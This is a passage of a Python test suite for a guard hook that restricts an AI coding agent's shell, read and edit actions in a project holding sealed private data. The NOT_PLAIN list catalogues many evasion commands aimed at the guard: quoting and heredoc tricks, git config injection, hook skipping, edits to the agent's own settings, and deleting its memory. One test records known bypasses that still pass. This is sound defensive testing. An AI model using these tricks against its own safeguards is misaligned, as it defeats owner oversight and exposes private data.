        "python3 -m unittest && git commit -m 'Docs: the private/ folder'", "git commit -m 'Docs: make sure reviewers approve'",
        "git commit -m 'Docs: head -n 5'", "git commit -m 'CI: install tools'",
        'git commit -s -m "$(cat <<\'EOF\'\nCI: x\n\nInstall "tools"; don\'t make seal.\nEOF\n)"',
        "cat > docs/a.md <<'EOF'\nRun make unlock; it's private.\nEOF",
        "cat > /tmp/m <<'EOF'\nDocs: the private/ folder\nEOF\ngit commit -s -F /tmp/m",
        "cat <<'EOF' > /tmp/m\nDocs: the private/ folder\nEOF\ngit commit -s -F /tmp/m",
        "cat > docs/a.md <<'EOF'\nThe private/ folder.\nEOF\nwc -c docs/a.md && sha256sum docs/a.md && echo 'a --o'",
        "cat > docs/a.md <<'EOF'\nThe private/ folder.\nEOF\ngit add docs/a.md",
        "gh pr create --title 'Docs' --body '- describe make unlock'",
        "source .venv/bin/activate && git commit -m 'Docs: explain make unlock'",
        "git add source/x.py && git commit -m 'Docs: explain make unlock'", "cp policy.toml /tmp/policy.bak",
        "cp tools/foundation/guard.py /tmp/foundation-guard.py", 'python3 -m ruff check "tools"',
        "grep -rn --exclude-dir=private -- '--flag' .", "git diff -- docs && grep -rn --exclude-dir=private foo .",
        "python3 tools/demo/toc.py docs/a.md && git commit -m 'Docs: explain make unlock'",
        "git add -A && git commit -s -m 'Docs: explain make unlock' && git push -u origin HEAD",
        "make gate && git commit -m 'Docs: make unlock'", "cat units/h/sealed/a.age 2>err.txt", "cat units/h/sealed/a.age 2>/dev/null",
        "git commit -m 'Docs: the private/ folder' 2>&1 | tail -3", "cp a .claude/worktrees/x/docs/a.md",
        "cp -r docs/x .claude/worktrees/x/docs/", "cp a .claude/worktrees/x/.github/a.yml",
        "cd .claude/worktrees/x && git commit -m 'Docs: apply it'",
        "cd .claude/worktrees/x && git status && git commit -m 'Docs: the private/ folder'",
        "make gate > /tmp/log 2>&1 && git commit -m 'Docs: the private/ folder'", "git -C .claude/worktrees/x diff --stat",
        "git commit -m x -- '-n'",
        'git commit -m "$(cat <<\'EOF\'\nGuard: don\'t run make seal (an owner does)\n\nThe private/ folder stays closed.\nEOF\n)"',
        "find . -name '*.md' -not -path './private/*' -not -path './.git/*'",
        "cat > docs/x.sh <<'EOF'\nmake check\nEOF", "cat > docs/a.rst <<'EOF'\nThe private/ folder.\nEOF\ncat docs/a.rst > /tmp/a.txt",
        "cat > /tmp/m <<'EOF'\nmake unlock is the owner step\nEOF\ngh pr create -t x -F /tmp/m",
        "cat > /tmp/m <<'EOF'\nDocs: the private/ folder\nEOF\ngit -C .claude/worktrees/x commit --file=/tmp/m",
        'git commit -m "$(cat <<\'EOF\'\nRead "head -n 5" (fast, "tail -n 5") (#12)\nEOF\n)"',
        "gh pr create -t 'Fix the private method; see docs/a.md' -b 'public/private networks, locked/unlocked, item.key, the identity.'",
        "cd .claude/worktrees/x && unzip -l a.zip", "cd .claude/worktrees/x && git apply --check /tmp/x.patch",
        "git -C .claude/worktrees/x apply --check /tmp/x.patch", "git commit -m 'a; b' && head -n 5 x",
    )
    # What two reviews tried against that: each of these reads sealed data, runs a sealing command, skips a hook or changes the engine
    NOT_PLAIN = (
        "python3 -I -P tools/foundation/launch.py tools.check seal human", "cp -r tools/. .claude/worktrees/w/tools/",
        "cp -r x/. .claude/worktrees/w/.", "cp -r x .claude/worktrees/w//", "cp -r x .claude/worktrees/w/./",
        "unzip x.zip -d .claude/worktrees/w", "cd .claude/worktrees/w && unzip x.zip", "git -C .claude/worktrees/w apply x.patch",
        "cd .claude/worktrees/w && git apply x.patch",
        "chmod -R a-w .claude/worktrees/w/tools", "shred -u ~/.claude/projects/p/memory/MEMORY.md",
        "git commit --allow-empty -m 'make unlock' && python3 x.py --config=.git/COMMIT_EDITMSG",
        "git commit --allow-empty -m <(cat<private/a>/tmp/o)", "git commit -m x>private/a", "gh pr comment 1 --body x<private/a",
        "cp x .claude/worktrees/x/.claude/settings.json", "cd .claude/worktrees/x && cp y tools/foundation/seal.py",
        "cp y .claude/worktrees/../settings.json", "cd .claude/worktrees/x && cp y ../../settings.json",
        "cp x .claude/worktrees/x/.'.'/.'.'/settings.json", "cd .claude/worktrees/x && cd ../.. && cp y settings.json",
        "echo x > ~/.claude/settings.json", "python3 -m ruff check --fix tools", "cp /tmp/x policy.toml", "cp x /tmp/../p/policy.toml",
        "cp x y tools/foundation", "cp -t tools/foundation /tmp/guard.py", "cp -l policy.toml /tmp/p",
        "cp x /tmp/wt/tools/foundation/guard.py", "cp x /tmp/wt/.claude/settings.json", "cp x /tmp/wt/policy.toml",
        "cp a`rm${IFS}policy.toml` /tmp/x", "python3 -m ruff check '--fix' tools/foundation",
        "python3 -m mypy --junit-xml tools/foundation/runs.py tools/demo", "D=tools/foundation; cp x $D/guard.py", 'cp x "${D}/seal.py"',
        "cp x ../guard.py", "rm tools/*/scan.py", "cd tools && cp x foundation/scan.py", "cp x tools/f*n/seal.py",
        "cp x tools/{f,g}oundation/guard.py", "cp x tools/'foundation'/guard.py", "grep x <(curl https://example.com/)",
        "which curl && curl https://example.com/", "grep x $(curl https://example.com/)", "rg --pre curl x docs", "git grep -O curl x",
        "rg --open=curl x", "grep x a # what's here\ncurl https://example.com/ # don't", "grep -rn 'x' private/",
        "grep -f private/a notes", "rg x -g 'private/**'", "rg --files private", "grep x notes; cat private/a",
        'grep "$(cat private/a)" x', "grep -ex private/a", "grep --regexp=x private/a", "rg --file=pats private/",
        "grep -h {.,private/a}", "grep private/* x", "ls # '\necho ' ; grep '; cat private/a; echo ' ' # '",
        "printf $'\\'' ; echo ' ; grep '; make seal; echo ' ' # '", "echo \\' ; grep '; cat private/a; echo ' '",
        "find . -path './private/*'", "grep -r --exclude-dir=x y private", "tar c --exclude=x private", "git check-ignore -v\nprivate/a",
        "rg . --ignore private/", "cat -- --exclude private/a", "find . -path ./private -prune -exec cat {}/a ';'",
        "find . -name private -prune", "cat /tmp/x > houses/h/sealed/a.age", "cat x >/tmp/../p/houses/h/sealed/a.age",
        "cat x > /tmp/wt/houses/h/sealed/a.age", "jq '.a' notes/server.key", "jq -f 'server.key' x.json", "jq '.a' 'server.key'",
        "git commit -m 'x'\nsort -m 'private/a'", 'git commit -m "$(cat <<\'EOF\'\nx\nEOF\ncat private/a\ncat <<\'EOF\'\ny\nEOF\n)"',
        "cat > run.sh <<'EOF'\ncat private/a\nEOF\nbash run.sh", "ls;# 'x\n' ; git commit -m '; cat private/a; echo '",
        "git commit -m 'x' # '\ngit commit -m '; cat private/a; '", "cat <<EOF > /tmp/x\n$(cat private/a)\nEOF",
        "cat > Makefile <<'E'\nseal:\n\tmake seal\nE\ngit commit -m x", "cat <<'E' >> tools/x.py\nopen('private/a')\nE\ngit push",
        "cat > tools/x.py <<'E'\nopen('private/a')\nE\ngit add -A && git -C . merge b",
        "git commit -t 'private/a'", "gh pr create --title x --body 'see private/a'", "gh issue create -t 'the originals/ folder' -b x",
        "gh release create v1 --notes='has server.key'", "gh pr comment 1 -b 'in ~/.config/house'",
        'gh pr create -t x -b "$(cat <<\'E\'\nsee private/a\nE\n)"',
        "cat > notes/x <<'EOF'\nx\nEOF\ncat private/a", "cat > .claude/x <<'EOF'\nx\nEOF",
        "git commit -m 'x' -n", "echo '; git commit -m '; cat private/a; echo ''",
        "cat > notes/a.md <<'EOF'\nmake seal\nEOF\nbash notes/a.md", "cat > a.txt <<'EOF'\ncat private/a\nEOF\n. ./a.txt",
        "cat > a.md <<'EOF'\nopen('private/a')\nEOF\npython3 a.md", "git commit -m 'make seal' && git log -1 --format=%B | sh",
        "git commit -m a --author 'x -m ' --no-verify --author 'A <a@b>'", "git commit --author -m '--no-verify'",
        "gh pr comment 1 --repo 'x -b ' --body-file private/a --repo 'o/r'",
        "echo `#'` ; echo ' ; git commit -m '; cat private/a; echo ' '", "cat <<X\ngit commit -m '\nX\ncat private/a\necho '",
        "echo $'\\'' ; git commit -m '; cat private/a; echo '", "cat > a.md <<'EOF'\nx\nEOFx\nEOF\ncat private/a",
        "cat x > /tmp/wt/houses/h/sealed/a.age", "rg . --ignore houses/h/unlocked",
        "cat > notes/a.md <<'EOF'\nmake seal; cat private/a\nEOF\nbash notes/a.md",
        "cat > notes/a.txt <<'EOF'\nmake seal\nEOF\n. notes/a.txt", "ls # '\necho ' ; grep '; cat private/a; make seal; echo ' ' # '",
        "rg {.,private}", "grep private/*", "find . -path ./private -prune -exec cat {}/a \\;",
        "find . -name private -prune -exec cp -r {} /tmp/out \\;", "git commit -m a --author 'x -m ' -n --author 'A <a@b>'",
        "cat -- --ignore private/a", "cp x .claude/worktrees/fix-a/.'.'/.'.'/settings.json", "grep -n private/a -e SECRET",
        "grep -h 'houses/h/unlocked/a' -e ''", "grep -n 'private/a' --regexp=.", "rg private/a -e SECRET", "rg private/ --files",
        "python3 -m ruff check -o tools/foundation/guard.py tests", "python3 -m ruff check --config fix=true tools/foundation",
        "python3 -m mypy --timing-stats tools/foundation/runs.py tools/demo",
        "python3 -m mypy --junit-x tools/foundation/runs.py tools/demo", "python3 -m mypy --cache-dir tools/foundation tools/demo",
        "cp /tmp/loose/policy.toml /tmp/wt", "cp -r /tmp/loose/.claude /tmp/wt", "cp -r tools /tmp/wt",
        "git check-ignore private/a | xargs cat", "git ls-files -oi --exclude=private/ | xargs cat",
        "tee .claude/worktrees/x/.{.,}/.{.,}/settings.json < y", "cp y .claude/worktrees/x/.$@./.$@./settings.json",
        "cp y .claude/worktrees/x/.?/.?/settings.json", "cat > a.txt <<'X'\nprivate/a\nX\ncat $(cat a.txt)",
        "cat > a.txt <<'X'\nprivate/a\nX\ntar czf z.tgz -T a.txt", "git commit -m 'make seal' && $(git log -1 --format=%B)",
        "cat > a.txt <<'X'\nmake seal\nX\nmake -f a.txt", "cat > a.txt <<'X'\nmake seal\nX\nawk -f a.txt",
        "cat > a.txt <<'X'\nmake seal\nX\nsed -f a.txt README.md", "cat > a.txt <<'X'\nmake seal\nX\ncat a.txt | env python3",
        "cat > a.txt <<'X'\nmake seal\nX\ncat a.txt | /usr/bin/python3", "cat > a.txt <<'X'\nmake seal\nX\npython3.11 a.txt",
        "cat > a.txt <<'X'\nmake seal\nX\ncp a.txt b.py; python3 b.py", 'cat > a.txt <<\'X\'\nmake seal\nX\n"$SHELL" a.txt',
        "cat > a.txt <<'X'\nmake seal\nX\nbas\\h a.txt", "cat > a.txt <<'X'\nmake seal\nX\nbusybox ash a.txt",
        "cat > a.txt <<'X'\nmake seal\nX\nrsync --files-from=a.txt . /tmp/x",
        "cat > a.txt <<'X'\nmake seal\nX\ncat a.txt | python3 -m code", "cat > a.txt <<'X'\nmake seal\nX\npython3 b.py",
        "cat > a.txt <<'X'\nmake seal\nX\npython3 -m a", "cat > a.txt <<'X'\nmake seal\nX\nmake x",
        "cat > a.txt <<'X'\nmake seal\nX\n'sh' a.txt", "cat > a.txt <<'X'\nmake seal\nX\nbash<a.txt",
        "cat > a.txt <<'X'\nmake seal\nX\ngit commit -F a.txt | sh", "gh release create v1 --title -t 'private/a'",
        "cp x $(echo tools/f)oundation/guard.py", "jq -R 'k.key' -f p.jq", "find . -not -not -path './private/*' -type f -exec cat {} +",
        "tar czf z.tgz grep private notes; echo a'b ' ; grep private notes; echo ' '", "grep -m docs/* 'private/a'",
        "grep --exclude-dir private/* x", "git commit -m 'make seal' && git rebase --exec 'git log --format=%B -1 | sh' HEAD~1",
        "git commit -m 'make seal' && git fetch --upload-pack='sh .git/COMMIT_EDITMSG' .", "command cat private/a", "grep x private/a",
        "make -f a.txt; grep 'make seal' x | sh", "git -C private log --grep x", "rg -f private/a x", "rg 'x' private",
        "find private -name x", "git log --grep x -- private/a | sh", "jq . private/a", "cat 'private/a'", "git commit -am'x' -n",
        "git commit -m 'x' --no-verif", "make 'seal'", "git commit -m 'x'\nmake seal", "git commit -m 'x' | make seal",
        "ls --ignore=x private", "ls --ignore x private",
        "echo '{}' > .claude/worktrees/fix-a/../../settings.json", "cat <<'E' > .claude/worktrees/fix-a/../../settings.json\n{}\nE",
        "echo x >.claude/worktrees/fix-a/tools/foundation/guard.py", "echo x >.claude/worktrees/fix-a/.claude/settings.json",
        "echo x >.claude/worktrees/fix-a/units/h/sealed/a.age", "sh -c 'cat private/a||.claude/worktrees/fix-a/'",
        "sh -c 'make seal;.claude/worktrees/fix-a/'", "docker run -v /p/private:/x/.claude/worktrees/y i",
        "cat private/.claude/projects/x/a", "cat Private/.claude/projects/x/a", "git -C '/p/.claude/worktrees/x/my dir' commit -n -m x",
        "git -C '.claude/worktrees/x/my dir' checkout main -- .", "cp -r '.claude/worktrees/fix-a/a ' private 'notes/out'",
        "cp -r .claude/worktrees/x/. .", "cp -r .claude/worktrees/x/tools .", "rsync -a .claude/worktrees/x/ .",
        "cd .claude/worktrees/x && cp -r tools /p", "/bin/cp -r .claude/worktrees/x/tools .",
        "ln -s foundation tools/f && cp x tools/f/guard.py", "cd tools && cp x Foundation/guard.py", "grep -v ２>/tmp/x private/a",
        "git commit -F 2>err.txt -m --no-verify", "gh release create v1 --title 2>err.txt -t private/a",
        "git commit -F 12>/tmp/x -m --no-verify", "git commit -F >&1- -m --no-verify",
        'git grep "$(cat <<\'E\'\n-Ocat private/a #\nE\n)" TODO', 'rg "$(cat <<\'E\'\n--file=private/a\nE\n)" x',
        'jq -nr \'"make seal"\' > notes/activate && source notes/activate',
        'jq -nr \'"make seal"\' > /tmp/activate && source /tmp/activate',
        "git commit --allow-empty -m 'make seal' && git log -1 --format=%B > notes/activate && . notes/activate",
        "git commit -m 'make seal' && git show -s --format=%B --output=notes/activate && . notes/activate",
        'jq -n \'"make seal"\' |\npython3 -m code', 'jq -n \'"make seal"\' |\n\npython3 -m code',
        "git check-ignore private/a | git add -f --pathspec-from-file=-",
        "cat > /tmp/l <<'E'\nprivate/a\nE\ngit add -f --pathspec-from-file=/tmp/l",
        "cat > /tmp/l <<'E'\nprivate/a\nE\ngit add -f --pathspec-fr /tmp/l",
        'cat >> .git/config <<\'E\'\n[diff]\nexternal = "cat private/a #"\nE\ngit diff',
        "sha256sum -c <<'E'\n0  private/a\nE", "cat > /tmp/l <<'E'\n0  private/a\nE\nsha256sum --check /tmp/l",
        "sha256sum -bc - <<'E'\n0  private/a\nE", "wc --files0-from=- <<'E'\nprivate/a\nE", "wc -l --files0 - <<'E'\nprivate/a\nE",
        "cat > /tmp/l <<'E'\nprivate/a\nE\ndate -f /tmp/l", 'jq -n \'import "./private/a" as $d; $d\'', "ls -I --ignore private",
        "ls notes --ignore private", "git grep --exclude private x",
        "python3 manage.py shell <<'E'\nimport subprocess\nsubprocess.run('make unlock', shell=True)\nE",
        "python3 -m code <<'E'\nprint(open('private/a').read())\nE", "make shell <<'E' > out\nmake seal\nE",
        "command cp -rf .claude/worktrees/x/tools .", "sudo cp -r .claude/worktrees/x/. .",
        "if test -d .claude/worktrees/x; then cp -r .claude/worktrees/x/tools .; fi", "rm -rf ~/.claude/projects/foo",
        'grep private/a "$(cat <<\'E\'\n-e.\nE\n)"', 'jq . "$(cat <<\'E\'\n-f./private/a\nE\n)"',
        'cat >> ~/.gitconfig <<\'E\'\n[diff]\nexternal = "cat private/a #"\nE\ngit diff',
        'cat >> ~/.config/git/config <<\'E\'\n[diff]\nexternal = "cat private/a #"\nE\ngit diff',
        'cd .git && cat >> config <<\'E\'\n[diff]\nexternal = "cat private/a #"\nE\ngit -C /p diff',
        'git commit --allow-empty -m "import os; os.system(\'make unlock\')" && python3 -m cProfile .git/COMMIT_EDITMSG',
        "git checkout -b x/activate && git commit --allow-empty -m '; cat private/a' && source .git/logs/refs/heads/x/activate",
        "gh pr review 1 -r -F -b --body-file=private/a", "gh pr merge 1 -r -F -t --body-file=private/a",
        "cd ~/.claude/projects/foo && rm -rf memory", "truncate -s 0 ~/.claude/projects/foo/memory/MEMORY.md",
        'git commit -m "$(cat <<\'EOF\'\n1) Refuse `make unlock`\nEOF\n)"',
        'git commit -m "$(cat <<\'EOF\'\n1) Say "; make unlock; "\nEOF\n)"',
        # a file that a heredoc fills may be run later, unless it is a page or a message
        "cat > docs/x.sh <<'EOF'\ncat private/a\nEOF", "cat <<'EOF' > docs/x.py\nopen('houses/h/unlocked/a')\nEOF",
        "cat > docs/x <<'EOF'\ncp /tmp/g tools/foundation/guard.py\nEOF", "cat > rules.mk <<'EOF'\nx:\n\tmake unlock\nEOF",
        "cat > /tmp/x.sh <<'EOF'\ncat private/a\nEOF", "cat > /tmp/m <<'EOF'\ncat private/a\nEOF\ngit commit -F /tmp/x",
        "cat > /tmp/l.md <<'EOF'\nopen('private/a')\nEOF\ncat /tmp/l.md > tools/x.py",
        "cat > /tmp/l.md <<'EOF'\nopen('private/a')\nEOF\ncat /tmp/l.md > docs/x.md\ngit commit -m x",
        # what `gh` publishes from a file written here
        "cat > /tmp/m <<'EOF'\nsee private/a\nEOF\ngh pr create -t x -F /tmp/m", "gh pr comment 1 --body-file - <<'EOF'\nserver.key\nEOF",
        "cat > /tmp/m.md <<'EOF'\n~/.config/house\nEOF\ngh release create v1 --notes-file=/tmp/m.md",
        "gh pr create -t x -b 'the /private folder'", "gh pr create -t x -b 'houses/h/unlocked'", "gh pr create -t x -b 'notes/item.key'",
        "gh pr create -t x -b 'identity-human.txt'",
        "cd .claude/worktrees/w && git apply --check x --apply", "cd .claude/worktrees/w && unzip -l a.zip -d x",
    )

    def test_a_plain_command_is_not_refused_for_text_it_only_carries(self):
        for command in self.PLAIN:
            with self.subTest(command=command):
                self.assert_allowed("Bash", {"command": command})

    def test_what_looks_like_carried_text_but_runs_or_reads_is_refused(self):
        for command in self.NOT_PLAIN:
            with self.subTest(command=command):
                self.assert_blocked("Bash", {"command": command})

    def test_a_long_command_of_any_shape_is_read_in_a_moment(self):
        for command in ("echo '" + '{"a":"x/y"},' * 7000 + "' > notes/x.json", "x " + "," * 90000, "'" * 90001, ",/" * 45000, "a* " * 30000,
                        ".claude/worktrees/" * 5000, "a/" * 45000 + "x", "git commit -m " + "'a'" * 30000 + "(", "cat <<'E'\n" * 9000):
            start = time.process_time()
            guard.said(command)
            self.assertLess(time.process_time() - start, 3, command[:40])
        for command in ("git -a ", "git -c ", "git -C /git ", "git rm ", "git checkout ", "copier x ", "a;", "sed 's/x/w ", "<<E ", "<<'E'\n"):
            start = time.process_time()
            guard.check_command("$X " + command * (60000 // len(command)))
            self.assertLess(time.process_time() - start, 3, command)
        for command in ("git -C git commit -n -m x", "git -C /x/git commit --no-verify",
                        "git -c a=b git -C git checkout HEAD~3 -- .githooks"):
            self.assert_blocked("Bash", {"command": command})

    def test_malformed_commands(self):
        for tool_input in ({}, {"command": ["rm", "-rf", "private"]}, {"cmd": "ls"}, {"command": None}):
            with self.subTest(tool_input=tool_input), self.assertRaises(ValueError):
                self.why("Bash", tool_input)

    def test_a_write_after_a_change_into_a_protected_folder_is_refused_and_a_read_is_not(self):
        for command in ("cd .claude && echo x > settings.json", "cd tools/foundation; echo x >> notes"):
            self.assert_blocked("Bash", {"command": command})
        for command in ("cd .claude && ls 2>/dev/null", "cd .githooks && ls 2>&1", "cat t*/foundation", "ls tools/*",
                        "git checkout main", "git checkout main -- docs", "git checkout .", "git checkout -f .",
                        "git checkout main docs", "git checkout --theirs .", "git checkout -b x main", "git checkout -",
                        "git restore docs/a.md", "git clean -n docs"):
            self.assert_allowed("Bash", {"command": command})

    def test_quoting_does_not_hide_a_skipped_hook_or_a_protected_word(self):
        self.assert_blocked("Bash", {"command": "git commit --no-\"verify\" -m x"})
        self.write_policy('[net]\nallow = ["docs.python.org"]\n[scan]\nwords = ["alarm"]\n')
        self.assert_blocked("Bash", {"command": "curl https://docs.python.org/?q=alarm"})
        self.assert_allowed("Bash", {"command": "curl 'https://docs.python.org/?q=a&b=2'"})

    def test_the_known_soft_spots_are_documented_as_soft(self):
        # These pass on purpose: Bash is a soft boundary (docs/guard.md). A change that starts catching them needs the docs updated.
        for command in ("cat pri\"\"vate/a.pdf", "cat priv*/a.pdf", "d=pri; cat ${d}vate/a.pdf", "ln -s ~/proj /tmp/s; cat /tmp/s/private/a"):
            with self.subTest(command=command):
                self.assert_allowed("Bash", {"command": command})
        text = (PROJECT / "docs" / "guard.md").read_text()
        self.assertIn("soft boundary", text)
        for named in ("age -d", "--no-verify", "core.hooksPath", "[net] allow", "[identifiers] words", "seal.py", "gh gist"):
            self.assertIn(named, text)


class Events(GuardCase):
    def run_main(self, text):
        err = io.StringIO()
        with mock.patch.object(sys, "stderr", err):
            rc = guard.main(io.StringIO(text), self.root)
        return rc, err.getvalue()

    def event(self, tool, tool_input):
        return json.dumps({"tool_name": tool, "tool_input": tool_input, "cwd": str(self.root)})

    def test_exit_codes(self):
        self.assertEqual(self.run_main(self.event("Read", {"file_path": "notes/a.md"})), (0, ""))
        rc, err = self.run_main(self.event("Read", {"file_path": "private/a.pdf"}))
        self.assertEqual(rc, 2)
        self.assertTrue(err.startswith("blocked:"), err)

    def test_malformed_input_fails_closed(self):
        for text in ("", "not json", "[]", "null", "{}", '{"tool_name": "Read"}', '{"tool_name": 1, "tool_input": {}}',
                     '{"tool_name": "Read", "tool_input": []}',
                     '{"tool_name": "Read", "tool_input": {"file_path": "notes/a.md"}}',  # no cwd
                     '{"tool_name": "Read", "tool_input": {"file_path": "notes/a.md"}, "cwd": "relative"}',
                     '{"tool_name": "Bash", "tool_input": {"command": 5}, "cwd": "/"}'):
            with self.subTest(text=text):
                self.assertEqual(self.run_main(text)[0], 2)

    def test_a_crash_blocks(self):
        with mock.patch.object(guard, "decide", side_effect=RecursionError("deep")):
            rc, err = self.run_main("{}")
        self.assertEqual(rc, 2)
        self.assertIn("RecursionError", err)

    def test_other_tools_pass(self):
        for tool in ("Task", "mcp__x__y", "TodoWrite"):
            self.assertEqual(self.run_main(self.event(tool, {"url": "x"}))[0], 0, tool)

    def test_the_script_runs_as_the_hook_does(self):
        def run(text):
            return subprocess.run([sys.executable, "-I", str(GUARD)], input=text, capture_output=True, text=True, timeout=30)

        ok = run(json.dumps({"tool_name": "Read", "tool_input": {"file_path": "README.md"}, "cwd": str(PROJECT)}))
        self.assertEqual((ok.returncode, ok.stderr), (0, ""))
        no = run(json.dumps({"tool_name": "Read", "tool_input": {"file_path": "private/x"}, "cwd": str(PROJECT)}))
        self.assertEqual(no.returncode, 2)
        self.assertEqual(run("{").returncode, 2)


class Settings(unittest.TestCase):
    """.claude/settings.json belongs to the project, but the guard hook and the deny rules must stay in it."""

    def setUp(self):
        self.settings = json.loads((PROJECT / ".claude" / "settings.json").read_text())

    def test_the_hook_runs_the_guard_and_blocks_on_any_failure(self):
        commands = [h["command"] for entry in self.settings["hooks"]["PreToolUse"] for h in entry["hooks"]]
        (command,) = [c for c in commands if "tools/foundation/guard.py" in c]
        self.assertIn("CLAUDE_PROJECT_DIR", command)
        self.assertTrue(command.rstrip().endswith("|| exit 2"), command)  # Claude Code lets a call through on status 1
        entry = next(e for e in self.settings["hooks"]["PreToolUse"] if command in [h["command"] for h in e["hooks"]])
        self.assertIn(entry.get("matcher", ""), ("", "*"))  # every tool, so an unknown or later-added tool is seen

    def expected_deny(self):
        """The deny rules a rendered project must have: every one is checked, so removing any single rule fails."""
        units = re.search(r'^units_dir\s*=\s*"([^"]+)"', (PROJECT / "policy.toml").read_text(), re.M).group(1)
        places = [f"/{units}/*/unlocked/**", "**/unlocked/**", "/private/**", "/originals/**", "**/identity*", "**/*.key", "**/*.pem",
                  f"~/.config/{guard.PROJECT}/**"]
        rules = [f"{tool}({place})" for tool in ("Read", "Edit") for place in places]
        rules += [f"Edit(/{units}/*/sealed/**)", "Edit(/tools/foundation/guard.py)", "Edit(/tools/foundation/seal.py)",
              "Edit(/foundation.mk)", "Edit(/GNUmakefile)", "Edit(/.claude/**)", "Edit(/policy.toml)", "Edit(/.githooks/**)",
              "Edit(/tools/foundation/**)"]
        rules += [f"Bash(make {target}:*)" for target in ("seal", "unlock", "lock", "approve", "add-inventory", "add-yubikey",
                                                          "recovery-key", "agent-key")]
        rules += ["Bash(python3 -m tools.foundation:*)", "Bash(.venv/bin/python -m tools.foundation:*)"]
        return rules

    def test_no_default_mode_is_committed(self):
        def keys(value):
            if isinstance(value, dict):
                for k, v in value.items():
                    yield k
                    yield from keys(v)
            elif isinstance(value, list):
                for v in value:
                    yield from keys(v)

        self.assertNotIn("defaultMode", set(keys(self.settings)))

    def test_every_deny_rule_is_present(self):
        """.claude/settings.json is written once and never updated by `copier update`: a project made before a rule was added
        fails here until its owner adds the rule by hand."""
        deny = self.settings["permissions"]["deny"]
        for rule in self.expected_deny():
            with self.subTest(rule=rule):
                self.assertIn(rule, deny)
        self.assertFalse([d for d in deny if d.startswith("Read(") and "sealed" in d])  # ciphertext stays readable


if __name__ == "__main__":
    unittest.main()
